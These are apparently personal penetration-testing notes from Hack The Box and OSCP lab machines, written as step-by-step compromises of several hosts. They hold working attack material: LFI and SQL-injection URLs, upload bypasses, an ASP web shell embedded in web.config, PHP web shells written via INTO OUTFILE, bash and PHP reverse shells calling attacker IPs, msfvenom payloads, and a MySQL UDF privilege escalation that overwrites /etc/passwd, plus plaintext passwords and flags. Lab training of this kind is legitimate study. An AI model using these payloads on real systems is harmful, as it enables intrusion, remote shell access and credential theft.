nfsnobody:x:65534:65534:Anonymous NFS User:/var/lib/nfs:/sbin/nologin
sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
spamfilter:x:500:500::/home/spamfilter:/bin/bash
haldaemon:x:68:68:HAL daemon:/:/sbin/nologin
xfs:x:43:43:X Font Server:/etc/X11/fs:/sbin/nologin




beep
28 June 2018
17:35


jEhdIekWmdjE
Password admin


The machine was running elastix 2.2.x so we just googled it and got the Vtiger exploit :

https://www.exploit-db.com/exploits/37637/
https://www.exploit-db.com/exploits/18650/

#LFI Exploit:
/vtigercrm/graph.php?current_language=../../../../../../../..//etc/amportal.conf%00&module=Accoun
ts&action

This will give you the config files , always remember when you have a LFI look at the config for that
application might be viewable! In this case it was!


//The password file config

AMPDBHOST=localhost
AMPDBENGINE=mysql
# AMPDBNAME=asterisk
AMPDBUSER=asteriskuser
# AMPDBPASS=amp109
AMPDBPASS=jEhdIekWmdjE
AMPENGINE=asterisk
AMPMGRUSER=admin

## Page 425

#AMPMGRPASS=amp111
AMPMGRPASS=jEhdIekWmdjE


After login we managed to upload a reverss shell using the compnay details -
>then uploading a picture set burp to change the "shell.php;.jpg" to shell.php
then go to :
Upload :
https://10.10.10.7/vtigercrm/index.php?parenttab=Settings&module=Settings&action=Organization
Config

https://10.10.10.7/vtigercrm/test/logo/php-reverse-shell.php

Once got shell " sudo -l" you will see nmap is there you can run nmap as sudo and have root shell :


sh-3.2$ sudo nmap --interactive

Starting Nmap V. 4.11 ( http://www.insecure.org/nmap/ )
Welcome to Interactive Mode -- press h <enter> for help
nmap> !sh
id
uid=0(root) gid=0(root)
groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel)
cd /root
ls
anaconda-ks.cfg
elastix-pr-2.2-1.i386.rpm
install.log
install.log.syslog
postnochroot
root.txt
webmin-1.570-1.noarch.rpm
cat root.txt
D88e006123842106982acce0aaf453f0

## Page 426

bounty
05 July 2018

## Page 427

17:35


the use of the bounty

gobuster -u http://10.10.10.93 -w /usr/share/wordlists/dirbuster/directory-list-2.3-
medium.txt -t 110 -x asp,txt,aspx,exe,js


Gobuster v1.2           OJ Reeves (@TheColonial)
=====================================================
[+] Mode      : dir
[+] Url/Domain : http://10.10.10.93/
[+] Threads : 110
[+] Wordlist : /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Status codes : 301,302,307,200,204
[+] Extensions : .asp,.txt,.aspx,.exe,.js
=====================================================

/transfer.aspx (Status: 200)


****** knowing your target well!
so think of the thing your dirbusting.. if your looking for a page that is asp it wont
work on apache.. so make sure your check nikto then the header of the application
the website is writting in and then add that extension to gobuster. This will make
sure all of the above "-x" extensions is used.


after finding the transfer.aspx we manage to upload something

msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.6 LPORT=5558 -f
asp > shell.asp


msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.6 LPORT=5558 -f
asp > shell5558.asp


***************
the use of the file upload is not working i need to bypss jpg.
The content or header doesn't work so it doesn't check that, what it checks is the file
format so i need to double bypass or something else.

## Page 428

so this works when we get passed the jpg :
http://10.10.10.93/UploadedFiles/zeus.jpg


http://10.10.10.93/transfer.aspx/transfer.aspx

Get a new meterpreter shell for asp


So we know our target is IIS 7 so the jpg bypass wont work, we need to upload a
web.config file. This is the file which can be inserted with malicous stuff. Like a
command line asp .

The below is example, however pay attention if it’s not a windows 2008 + there will
not be a "/inetpub/wwwroot/ " which we can write to so make sure you change the
highlighted section.


<<aGbbnqNh.txt>>




<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script, Write">
     <add name="web_config" path="*.config" verb="*" modules="IsapiModule"
scriptProcessor="%windir%\system32\inetsrv\asp.dll" resourceType="Unspecified"
requireAccess="Write" preCondition="bitness64" />
    </handlers>
    <security>
     <requestFiltering>
       <fileExtensions>
         <remove fileExtension=".config" />
       </fileExtensions>
       <hiddenSegments>
         <remove segment="web.config" />
       </hiddenSegments>
     </requestFiltering>
    </security>
  </system.webServer>

## Page 429

</configuration>
<%@ LANGUAGE = VBScript.Encode%>
<%

 Dim oScript
 Dim oScriptNet
 Dim oFileSys, oFile
 Dim szCMD, szTempFile

On Error Resume Next

' -- create the COM objects that we will be using -- '
Set oScript = Server.CreateObject("WSCRIPT.SHELL")
Set oScriptNet = Server.CreateObject("WSCRIPT.NETWORK")
Set oFileSys = Server.CreateObject("Scripting.FileSystemObject")

' -- check for a command that we have posted -- '
szCMD = Request.Form(".CMD")
If (szCMD <> "") Then

  ' -- Use a poor man's pipe ... a temp file -- '
  szTempFile = "C:\inetpub\wwwroot\UploadedFiles\" & oFileSys.GetTempName( )
  Call oScript.Run ("cmd.exe /c " & szCMD & " > " & szTempFile, 0, True)
  Set oFile = oFileSys.OpenTextFile (szTempFile, 1, False, 0)

End If

%>
<HTML>
<BODY>
<FORM action="<%= Request.SserverVariables("URL") %>" method="POST">
<input type=text name=".CMD" size=45 value="<%= szCMD %>">
<input type=submit value="Run">
</FORM>
<PRE>
<%= "\\" & oScriptNet.ComputerName & "\" & oScriptNet.UserName %>
<br>
<%
 If (IsObject(oFile)) Then
   ' -- Read the output from our command and remove the temp file -- '
   On Error Resume Next
   Response.Write Server.HTMLEncode(oFile.ReadAll)
   oFile.Close

## Page 430

Call oFileSys.DeleteFile(szTempFile, True)
 End If
%>
</BODY>
</HTML>



Then we managed to execute a shell back to my machine :

msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.6 LPORT=5558 -f
exe > shell.exe

\\10.10.14.6\ROPNOP\shell.exe




Privieldge scaltion


Host Name:              BOUNTY
OS Name:               Microsoft Windows Server 2008 R2 Datacenter
OS Version:            6.1.7600 N/A Build 7600
OS Manufacturer:           Microsoft Corporation
OS Configuration:         Standalone Server
OS Build Type:           Multiprocessor Free
Registered Owner:          Windows User
Registered Organization:
Product ID:            55041-402-3606965-84760
Original Install Date: 5/30/2018, 12:22:24 AM
System Boot Time:          7/6/2018, 12:46:37 AM
System Manufacturer:         VMware, Inc.
System Model:             VMware Virtual Platform
System Type:             x64-based PC
Processor(s):          1 Processor(s) Installed.
                 [01]: AMD64 Family 23 Model 1 Stepping 2 AuthenticAMD ~1996 Mhz
BIOS Version:           Phoenix Technologies LTD 6.00, 4/5/2016
Windows Directory:          C:\Windows
System Directory:         C:\Windows\system32
Boot Device:            \Device\HarddiskVolume1
System Locale:           en-us;English (United States)

## Page 431

Input Locale:         en-us;English (United States)
Time Zone:            (UTC+02:00) Athens, Bucharest, Istanbul
Total Physical Memory: 2,047 MB
Available Physical Memory: 1,617 MB
Virtual Memory: Max Size: 4,095 MB
Virtual Memory: Available: 3,641 MB
Virtual Memory: In Use: 454 MB
Page File Location(s): C:\pagefile.sys
Domain:             WORKGROUP
Logon Server:          N/A
Hotfix(s):         N/A
Network Card(s):        1 NIC(s) Installed.
               [01]: Intel(R) PRO/1000 MT Network Connection
                   Connection Name: Local Area Connection
                   DHCP Enabled: No
                   IP address(es)
                   [01]: 10.10.10.93


set AutoRunScript                                     This will move you
post/windows/manage/migrate                          to a x64 process

The use of the x64 payload and meterpreter handler ensures we are getting a x64
session and can run post exploits for the correct architecture so it will end up
working.




Use "run post/multi/recon/local_exploit_suggester"

## Page 432

The exploit used : windows/local/ms10_092_schelevator

Windows 2008 r2 x64

//proof

Volume in drive C has no label.
Volume Serial Number is 5084-30B0


Directory of c:\Users\Administrator\Desktop


05/31/2018 12:18 AM <DIR>                  .
05/31/2018 12:18 AM <DIR>                  ..
05/31/2018 12:18 AM                282 desktop.ini
05/31/2018 12:18 AM                 32 root.txt
          2 File(s)       314 bytes
          2 Dir(s) 11,880,316,928 bytes free


c:\Users\Administrator\Desktop>type root.txt
type root.txt
c837f7b699feef5475a0c079f9d4f5ea




Exam tips
14 May 2018
10:20



The windows exploits that might be use :

Microsoft Windows NT/2K/XP/2K3/VISTA/2K8/7 NtVdmControl()->KiTrap0d local ring0 exploit.
Google flags this as malware so only use this if you know what you are doing. The password to
unarchive this zip is the word "infected"

https://packetstormsecurity.com/filedesc/KiTrap0D.zip.html

Th download : https://packetstormsecurity.com/files/download/85449/KiTrap0D.zip

How to use :

## Page 433

Upload the vdmexploit.dll and the vdmallowed.exe and then execute the .exe and migrate to the PID
and become root . T
Password for it is infected


Another Exploit :


https://github.com/hexx0r/CVE-2016-0051 - MS-016
Also : ms09-050, ms08-067, ms17-010



So if you had a python which was being executed by root we can edit it and include the reverse shell
python by make it a single like each one

## Page 434

Reel
06 July 2018
12:21




145
Tuesday, May 15, 2018
6:27 PM


The enumeration stage showed that the service 8080 is using engine service
desk
Default pass :
Administrator administrator

The service is vulnerable to LFI and JSP upload the below script was used

https://github.com/Trek333/ManageEngineFileUploadExploit

## Page 435

//create the JSP handler add the cookies ( the first value in burp suite) then
listen for the shell coming back!!

## Page 436

Once connected the service was running as root and captured the the
proof.txt

## Page 437

//REF


//NMAP

## Page 438

root@kali:~# nmap -sS -sV 10.11.1.145 -T 4 -A -O

Starting Nmap 7.50 ( https://nmap.org ) at 2018-05-15 12:29 EDT
Nmap scan report for 10.11.1.145
Host is up (0.11s latency).
Not shown: 995 filtered ports
PORT STATE SERVICE            VERSION
135/tcp open msrpc           Microsoft Windows RPC
139/tcp open netbios-ssn       Microsoft Windows netbios-ssn
445/tcp open microsoft-ds      Windows Server (R) 2008 Standard 6001
Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
3389/tcp open ssl/ms-wbt-server?
| ssl-cert: Subject: commonName=HELPDESK
| Not valid before: 2016-12-15T14:30:47
|_Not valid after: 2017-06-16T14:30:47
|_ssl-date: 2018-05-15T16:28:26+00:00; -2m17s from scanner time.
8080/tcp open http           Apache Tomcat/Coyote JSP engine 1.1
| http-cookie-flags:
| /:
| JSESSIONID:
|_ httponly flag not set
|_http-server-header: Apache-Coyote/1.1
|_http-title: ManageEngine ServiceDesk Plus
MAC Address: 00:50:56:B8:D7:AC (VMware)
Warning: OSScan results may be unreliable because we could not find at least
1 open and 1 closed port
Device type: general purpose|phone|specialized
Running (JUST GUESSING): Microsoft Windows 7|8|Phone|2008|8.1|Vista
(96%)
OS CPE: cpe:/o:microsoft:windows_7 cpe:/o:microsoft:windows_8
cpe:/o:microsoft:windows cpe:/o:microsoft:windows_server_2008:r2
cpe:/o:microsoft:windows_8.1 cpe:/o:microsoft:windows_vista::-
cpe:/o:microsoft:windows_vista::sp1
Aggressive OS guesses: Microsoft Windows 7 (96%), Microsoft Windows 8.1
Update 1 (92%), Microsoft Windows Phone 7.5 or 8.0 (92%), Microsoft
Windows Server 2008 R2 (91%), Microsoft Windows Server 2008 R2 or
Windows 8.1 (91%), Microsoft Windows Server 2008 R2 SP1 or Windows 8
(91%), Microsoft Windows 7 Professional or Windows 8 (91%), Microsoft
Windows 7 SP1 or Windows Server 2008 R2 (91%), Microsoft Windows 7 SP1

## Page 439

or Windows Server 2008 SP2 or 2008 R2 SP1 (91%), Microsoft Windows Vista
SP0 or SP1, Windows Server 2008 SP1, or Windows 7 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: Host: HELPDESK; OS: Windows; CPE: cpe:/o:microsoft:windows,
cpe:/o:microsoft:windows_server_2008:r2

Host script results:
|_clock-skew: mean: -2m17s, deviation: 0s, median: -2m17s
|_nbstat: NetBIOS name: HELPDESK, NetBIOS user: <unknown>, NetBIOS MAC:
00:50:56:b8:d7:ac (VMware)
| smb-os-discovery:
| OS: Windows Server (R) 2008 Standard 6001 Service Pack 1 (Windows
Server (R) 2008 Standard 6.0)
| OS CPE: cpe:/o:microsoft:windows_server_2008::sp1
| Computer name: HELPDESK
| NetBIOS computer name: HELPDESK\x00
| Workgroup: WORKGROUP\x00
|_ System time: 2018-05-15T09:28:26-07:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server supports SMBv2 protocol

TRACEROUTE
HOP RTT   ADDRESS
1 109.35 ms 10.11.1.145




146 -Susie
Tuesday, May 15, 2018
9:58 PM


OS :

## Page 440

uname -a
Linux susie 2.6.32-5-686 #1 SMP Mon Jun 13 04:13:06 UTC 2011 i686
GNU/Linux
lsb_release -a
//bin/sh: line 20: lsb_release: command not found

cat /etc/issue
Debian GNU/Linux 6.0 \n \l




//exploit

https://github.com/Muhammd/ProFTPD-
1.3.3a/blob/master/ProFTPD_exploit.py

Setup the php reverse shell handler , the reason ftp shells reverse ones is
because they do not do "/bin/sh" automatically and we need to use the
"CMD=/bin/sh"

## Page 441

The machine was running FTPD as root!
//Proof.txt




The other perl scripts did not work for some reason , I think it was due to the
listener being on a port that it didn’t work .




popcorn

## Page 442

06 July 2018
17:44


So port 80 was open

The machine was running torrent hoster which you can edit the exisit torrent and bypass the jpg by
doing the basic shell.php;.jpg and change it to php using burp.

Then browesed to the shell location

http://10.10.10.6/torrent/upload/723bc28f9b6f924cca68ccdff96b6190566ca6b4.php?act=backc

Which was where the location of the picture was

Got a connection back

The machine was running

Linux popcorn 2.6.31-14-generic-pae #48-Ubuntu SMP Fri Oct 16 15:22:42 UTC 2009 i686 GNU/Linux

The 2.6.31 is vulnerable to dirty cow

https://www.exploit-db.com/exploits/40839/

Complied and ssh into the box as firefart behnam



root.txt
firefart@popcorn:~# cat root.txt
f122331023a9393319a0370129fd9b14
firefart@popcorn:~# whoami
firefart




202
Tuesday, May 15, 2018
11:19 PM


The use of the : https://www.exploit-db.com/exploits/42780/ for non
metasploit
https://packetstormsecurity.com/files/135572/Oracle-9i-XDB-FTP-Pass-
Overflow.html

## Page 443

ot shown: 982 closed ports
PORT STATE SERVICE VERSION
21/tcp open ftp        Microsoft ftpd 5.0
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp open http        Microsoft IIS httpd 5.0
| http-cookie-flags:
| /:
| ASPSESSIONIDAQCQQDQC:
|_ httponly flag not set
| http-methods:
|_ Potentially risky methods: TRACE COPY PROPFIND SEARCH LOCK UNLOCK
DELETE PUT MOVE MKCOL PROPPATCH
|_http-server-header: Microsoft-IIS/5.0
|_http-title: Under Construction
| http-webdav-scan:
| Server Type: Microsoft-IIS/5.0
| Public Options: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST, COPY,
MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
| Server Date: Tue, 15 May 2018 21:20:47 GMT
| Allowed Methods: OPTIONS, TRACE, GET, HEAD, COPY, PROPFIND, SEARCH,
LOCK, UNLOCK
|_ WebDAV type: Unkown
135/tcp open msrpc        Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
443/tcp open https?
445/tcp open microsoft-ds Windows 2000 microsoft-ds
1029/tcp open msrpc       Microsoft Windows RPC
1033/tcp open msrpc       Microsoft Windows RPC
1034/tcp open msrpc       Microsoft Windows RPC
1038/tcp open oracle      Oracle Database
1521/tcp open oracle-tns Oracle TNS Listener 9.2.0.1.0 (for 32-bit Windows)
2030/tcp open oracle-mts Oracle MTS Recovery Service
2100/tcp open ftp       Oracle Enterprise XML DB ftpd 9.2.0.1.0
3372/tcp open msdtc       Microsoft Distributed Transaction Coordinator
3389/tcp open tcpwrapped
4443/tcp open ssl/pharos?
|_ssl-date: 2018-05-15T21:20:49+00:00; -2m17s from scanner time.
| sslv2:
| SSLv2 supported
| ciphers:

## Page 444

| SSL2_DES_64_CBC_WITH_MD5
| SSL2_RC4_128_EXPORT40_WITH_MD5
| SSL2_DES_192_EDE3_CBC_WITH_MD5
| SSL2_RC4_128_WITH_MD5
|_ SSL2_RC4_64_WITH_MD5
7778/tcp open http        Oracle HTTP Server Powered by Apache 1.3.22
(mod_plsql/3.0.9.8.3b mod_ssl/2.8.5 OpenSSL/0.9.6b mod_fastcgi/2.2.12
mod_oprocmgr/1.0 mod_perl/1.25)
|_hadoop-datanode-info:
|_hadoop-jobtracker-info:
|_hadoop-tasktracker-info:
|_hbase-master-info:
|_http-generator: Mozilla/4.72 [en] (WinNT; U) [Netscape]
| http-methods:
|_ Potentially risky methods: TRACE
|_http-server-header: Oracle HTTP Server Powered by Apache/1.3.22 (Win32)
mod_plsql/3.0.9.8.3b mod_ssl/2.8.5 OpenSSL/0.9.6b mod_fastcgi/2.2.12
mod_oprocmgr/1.0 mod_perl/1.25
|_http-title: Oracle HTTP Server Index
8080/tcp open http        Oracle XML DB Enterprise Edition httpd 9.2.0.1.0
(Oracle9i Enterprise Edition Release)
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_ Basic realm=XDB
|_http-server-header: Oracle XML DB/Oracle9i Enterprise Edition Release
9.2.0.1.0 - Production
|_http-title: 400 Bad Request
MAC Address: 00:50:56:B8:81:A5 (VMware)
No exact OS matches for host (If you know what OS is running on it, see
https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.50%E=4%D=5/15%OT=21%CT=1%CU=30637%PV=Y%DS=1%DC=
D%G=Y%M=005056%T
OS:M=5AFB508B%P=i686-pc-linux-
gnu)SEQ(SP=101%GCD=1%ISR=103%TI=I%TS=0)OPS(O1
OS:=M529NW0NNT00NNS%O2=M529NW0NNT00NNS%O3=M529NW0NNT00
%O4=M529NW0NNT00NNS%O
OS:5=M529NW0NNT00NNS%O6=M529NNT00NNS)WIN(W1=FAF0%W2=FAF0
%W3=FAF0%W4=FAF0%W5

## Page 445

OS:=FAF0%W6=FAF0)ECN(R=Y%DF=Y%T=80%W=FAF0%O=M529NW0NNS%CC=
N%Q=)T1(R=Y%DF=Y%
OS:T=80%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=N)T5(R=Y%DF=N
%T=80%W=0%S=Z
OS:%A=S+%F=AR%O=%RD=0%Q=)T6(R=N)T7(R=N)U1(R=Y%DF=N%T=80%IPL=3
8%UN=0%RIPL=G%
OS:RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=S%T=80%CD=Z)

Network Distance: 1 hop
Service Info: Host: oracle; OSs: Windows, Windows 2000; CPE:
cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_2000

Host script results:
|_clock-skew: mean: -2m17s, deviation: 0s, median: -2m17s
|_nbstat: NetBIOS name: ORACLE, NetBIOS user: <unknown>, NetBIOS MAC:
00:50:56:b8:81:a5 (VMware)
| smb-os-discovery:
| OS: Windows 2000 (Windows 2000 LAN Manager)
| OS CPE: cpe:/o:microsoft:windows_2000::-
| Computer name: oracle
| NetBIOS computer name: ORACLE\x00
| Domain name: acme.local
| FQDN: oracle.acme.local
|_ System time: 2018-05-15T23:20:49+02:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server doesn't support SMBv2 protocol

TRACEROUTE
HOP RTT   ADDRESS
1 113.44 ms 10.11.1.202


So I ran davtest against all of the ports that displayed an nothing happened

## Page 446

The Oracle XML DB Enterprise Edition httpd 9.2.0.1.0 (Oracle9i Enterprise
Edition Release)
Shows that the port 8080 is running 9.2.0.10 so after some research there is a
exploit presented on metasploit and python.


Metaspolit : msf exploit(windows/http/oracle9i_xdb_pass) > run

I used the manual python method and it works also as bind shell! We need to
connect to it

## Page 447

And also the metasploit method

## Page 448

252
Saturday, May 19, 2018
9:45 PM
Password bzuisJDnuI6WUDl
For j0mes

## Page 449

Unicorn Scan was used to scan the host for a faster result.

unicornscan 10.11.1.252 -p 1-65535 -I –v

Ports found : 8888, 8000 , 22000

//ref
http://www.vulnerabilityassessment.co.uk/unicorn.htm

Two pages :

10.11.1.252:8000 – login page
10.11.1.252:8888


There is a login page using "timeclock software" this is vulnber to sqlinjection, I
was not able to get the version number of application. The attempt of
bypassing the authentication using sql injection was attempted.

Using the wordlist :
https://pentestlab.blog/2012/12/24/sql-injection-authentication-bypass-
cheat-sheet/

Login successful : admin' or '1'='1'#

Wordlist was done using burp suite attacking and injecting into the usrename
and password field . The results came back with HTTP 200 and check the
response for the admin successful login!

After successfully login in we see the users page, where we can obtain the
username and passwords.

## Page 450

Using the below exploit for the "timeclock software"
https://www.exploit-db.com/exploits/39404/

I was able to inject into the different menus.

//vulnerable - testing the vulnerability of sql injection

Good site : http://securityidiots.com/Web-Pentest/SQL-Injection/time-based-blind-injection.html


http://10.11.1.252:8000/edit_user.php?user_id=11and sleep(10)--

This as well : =11 and sleep(10)#

After knowing is vulnerable and found the columns, I started with the basic
enumeration of the sql injection by finding the columns there was which was 6.

## Page 451

I tried to read the "etc/passwd" and was not able to load_file. After playing
around and fuzzing I was missing the " - " after the user_id ( marked as red).

http://10.11.1.252:8000/edit_user.php?user_id=-
7579%20union%20all%20select%201,2,3,4,%22%3C?php`bash%20-
i%20%3E&%20/dev/tcp/10.11.0.72/1234%200%3E&1`;?%3E%22,6%20into%20
OUTFILE%20%27/var/www/html/shell1.php%27


//Successful SQL injection

//The use of the "hex" coder was used to convert "/etc/passwd" to hex as MYSQL
likes HEX but in this case both was tested and they both worked, however a good
exam tip to try it in the hex coder.
http://10.11.1.252:8000/edit_user.php?user_id=-
1%20UNION%20ALL%20SELECT%201,2,3,4,5,load_file(%22/etc/passwd%22)--

//hex version , I added "0x" to the start to ensure it knows is hex

http://10.11.1.252:8000/edit_user.php?user_id=-
1%20UNION%20ALL%20SELECT%201,2,3,4,5,load_file(0x2f6574632f70617373
7764)--+




After looking at the users page in the login and the password file I noticed that the user " j0hn" exist
on both of them.

## Page 452

//web shell – back door

I did try to get a shell reverse shell back but it kept failing however I did get a
"exec command line" webshell back.

http://10.11.1.252:8000/edit_user.php?user_id=-7579 union all select
1,2,3,4,"<?php echo shell_exec($_GET['cmd']);?>",6 into OUTFILE
'/var/www/html/shell.php'
This is injecting shell_exec into the html as "shell.php"




AFter looking at the shell.php is saved by "root" this can be intresting for later on, it shows mysql has
root permissions.


I have tried wget to get files across but non worked there is a proxy firewall in front of it and it
would not work! I have tested this but outputting the result into a so we can view it .

## Page 453

After seeing that we were not able to get the reverse shell working or even a
C99.php so I tried the SSH port which was discovered during my enumeration.




I tried login with j0hn and password :

ssh j0hn@10.11.1.252 -p 22000
password : bzuisJDnuI6WUDl

After enumeration the machine IP is on the Dev network 10.2.2.x

## Page 454

j0hn@timeclock ~]$ netstat -ant
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address                     Foreign Address          State
tcp     0    0 0.0.0.0:3306               0.0.0.0:*               LISTEN
tcp     0    0 0.0.0.0:111                0.0.0.0:*            LISTEN
tcp     0    0 127.0.0.1:631               0.0.0.0:*               LISTEN
tcp     0    0 0.0.0.0:860                0.0.0.0:*            LISTEN
tcp     0    0 :::80               :::*                  LISTEN
tcp     0    0 :::22               :::*                  LISTEN
tcp     0    0 :::443              :::*                   LISTEN
tcp     0 0 ::ffff:10.2.2.218:22            ::ffff:10.11.0.72:54684         ESTABLISHED ///the network
10.2.2.218 ...
tcp     0    0 ::ffff:10.2.2.218:22         ::ffff:10.11.0.72:54664         ESTABLISHED
tcp     0 812 ::ffff:10.2.2.218:22            ::ffff:10.11.0.72:54688        ESTABLISHED
[j0hn@timeclock ~]$
[j0hn@timeclock ~]$
[j0hn@timeclock ~]$ lsb_release -a
LSB Version: :core-3.1-ia32:core-3.1-noarch:graphics-3.1-ia32:graphics-3.1-noarch
Distributor ID: CentOS
Description: CentOS release 5.4 (Final)
Release: 5.4
Codename: Final
[j0hn@timeclock ~]$



The machine even has Nmap this can be used to root other machines within
the dev network .

After enumeration I noticed that the mysql is ran as root and MYSQL is running
version 5.0.77.. this makes it vulnerable to UDF dynamic library

https://www.exploit-db.com/exploits/1518/

After following the instructions I managed to get shell.

// how to work the exploit
The exploit was ran in the /tmp folder.

## Page 455

Made these changes to make it work for me :

mysql> select * from foo into dumpfile '/usr/lib/1518.so';
mysql> select do_system('echo root::0:0:root:/bin/bash > /etc/passwd '); // look into not over
writing the whole "passwd file" use "sed" for find and replace




Good demo to follow :

http://wg135.github.io/blog/2016/08/12/lord-the-root/



//test version of the proof and network-secret

## Page 456

mysql> \! sh
sh-3.2$ id
uid=500 gid=500(j0hn) groups=500(j0hn)
sh-3.2$ cat /etc/passwd
root::0:0:root:/root:/bin/bash
sh-3.2$ su
[root@timeclock tmp]# cd /root
[root@timeclock ~]# ls
network-secret.txt proof.txt
[root@timeclock ~]# cat network-secret.txt
9be35de7610eb55b8c1aeb6e18bf4c9f[
root@timeclock ~]# cat proof.txt
f3e6935371c04420da59db4d1944df1f
[root@timeclock ~]#
[root@timeclock ~]# cat network-secret.txt
9be35de7610eb55b8c1aeb6e18bf4c9f[root@timeclock ~]#
[root@timeclock ~]#
[root@timeclock ~]# useradd behnam behnam



//copy of the password file


root:x:0:0:root:/root:/bin/bashbin:x:1:1:bin:/bin:/sbin/nologindaemon:x:2:2:d
aemon:/sbin:/sbin/nologinadm:x:3:4:adm:/var/adm:/sbin/nologinlp:x:4:7:lp:/v
ar/spool/lpd:/sbin/nologinsync:x:5:0:sync:/sbin:/bin/syncshutdown:x:6:0:shut
down:/sbin:/sbin/shutdownhalt:x:7:0:halt:/sbin:/sbin/haltmail:x:8:12:mail:/var
/spool/mail:/sbin/nologinnews:x:9:13:news:/etc/news:uucp:x:10:14:uucp:/var
/spool/uucp:/sbin/nologinoperator:x:11:0:operator:/root:/sbin/nologingames:
x:12:100:games:/usr/games:/sbin/nologingopher:x:13:30:gopher:/var/gopher:
/sbin/nologinftp:x:14:50:FTP
User:/var/ftp:/sbin/nologinnobody:x:99:99:Nobody:/:/sbin/nologinrpm:x:37:3
7::/var/lib/rpm:/sbin/nologindbus:x:81:81:System message
bus:/:/sbin/nologinapache:x:48:48:Apache:/var/www:/sbin/nologinavahi:x:70:
70:Avahi
daemon:/:/sbin/nologinmailnull:x:47:47::/var/spool/mqueue:/sbin/nologinsm
msp:x:51:51::/var/spool/mqueue:/sbin/nologindistcache:x:94:94:Distcache:/:/
sbin/nologinnscd:x:28:28:NSCD Daemon:/:/sbin/nologinvcsa:x:69:69:virtual
console memory owner:/dev:/sbin/nologinhaldaemon:x:68:68:HAL
daemon:/:/sbin/nologinrpc:x:32:32:Portmapper RPC

## Page 457

user:/:/sbin/nologinrpcuser:x:29:29:RPC Service
User:/var/lib/nfs:/sbin/nologinnfsnobody:x:65534:65534:Anonymous NFS
User:/var/lib/nfs:/sbin/nologinnamed:x:25:25:Named:/var/named:/sbin/nologi
nsshd:x:74:74:Privilege-separated
SSH:/var/empty/sshd:/sbin/nologindovecot:x:97:97:dovecot:/usr/libexec/dove
cot:/sbin/nologinwebalizer:x:67:67:Webalizer:/var/www/usage:/sbin/nologins
quid:x:23:23::/var/spool/squid:/sbin/nologinpcap:x:77:77::/var/arpwatch:/sbin
/nologinavahi-autoipd:x:100:101:avahi-autoipd:/var/lib/avahi-
autoipd:/sbin/nologinmysql:x:27:27:MySQL
Server:/var/lib/mysql:/bin/bashj0hn:x:500:500::/home/j0hn:/bin/bash


//The different attemps of MYSQL
http://10.11.22.142/comment.php?id=738 union all select
1,2,3,4,@@version,6

http://10.11.22.142/comment.php?id=738 union all select
1,2,3,4,@@version,6--


http://10.11.1.252:8000/edit_user.php?user_id=11 order by 1,2,3,4,5,6--


c:/windows/system32/drivers/etc/hosts

Id=738 union select 1,2,3,4,load_file("etc/passwd"),6


http://10.11.1.252:8000/edit_user.php?user_id=-7579 UNION ALL SELECT
1,2,3,4,5,LOAD_FILE(0x2f6574632f706173737764)--+




//backdoor .. this is being created by root

## Page 458

http://10.11.1.252:8000/edit_user.php?user_id=-7579 union all select
1,2,3,4,"<?php echo shell_exec($_GET['cmd']);?>",6 into OUTFILE
'/var/www/html/shell.php'


http://eelsivart.blogspot.co.uk/2011/06/going-from-sql-injection-to-
reverse.html


http://10.11.1.252:8000/shell.php?cmd=pwd

1 2 3 4 /var/www/html 6


bash -i >& /dev/tcp/10.11.0.162/8888 0>&1

php -r '$sock=fsockopen("10.11.0.162",8000);exec("/bin/sh -i <&3 >&3
2>&3");'




//to download a shell

wget http://10.11.0.162/madphp.php; ls -lah



//check the permission and shell.php is on root , but when we execute it is as
"apache" not root

the shell we created is with root permissions




10.11.1.252:8000/edit_user.php?user_id=-7579 union all select 1,2,3,4,"<?php
system(‘mkdir hello’);?>",6 into OUTFILE '/var/www/html/shellrevt.php'

"<?php echo shell_exec('mkdir hello');?>"

## Page 459

//creating mkdir hello

10.11.1.252:8000/edit_user.php?user_id=-7579 union all select 1,2,3,4,"<?php
echo shell_exec('mkdir hello');?>",6--

"<?php echo shell_exec('mkdir hello');?>"

<?php system(‘mkdir hello’);?>",6


https://securism.wordpress.com/oscp-notes-exploitation/


http://10.11.1.252:8000/edit_user.php?user_id=-
7579%20union%20all%20select%201,2,3,4,%22%3C?php echo
shell_exec(mkdir hello);?>".6--




php -r '$sock=fsockopen("10.11.0.162",8000);exec("/bin/sh -i <&3 >&3
2>&3");'


union all select 1,2,3,4,6,user()--



http://eelsivart.blogspot.co.uk/2011/06/going-from-sql-injection-to-
reverse.html

We currently have non interactive web shell make it interactive :

https://github.com/Arrexel/phpbash

https://dook.biz/tag/privesc/

1518.c
Exploit

## Page 460

https://github.com/reider-roque/linpostexp/blob/master/linprivchecker.py




RROR 1064 (42000): You have an error in your SQL syntax; check the manual
that corresponds to your MySQL server version for the right syntax to use near
'/!sh
id' at line 1




10.11.1.234
Thursday, May 24, 2018
12:24 AM




msf auxiliary(scanner/http/wordpress_scanner) > run

[*] Trying 10.11.1.234
[+] 10.11.1.234 running Wordpress 3.3.1
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed



PORT STATE SERVICE VERSION
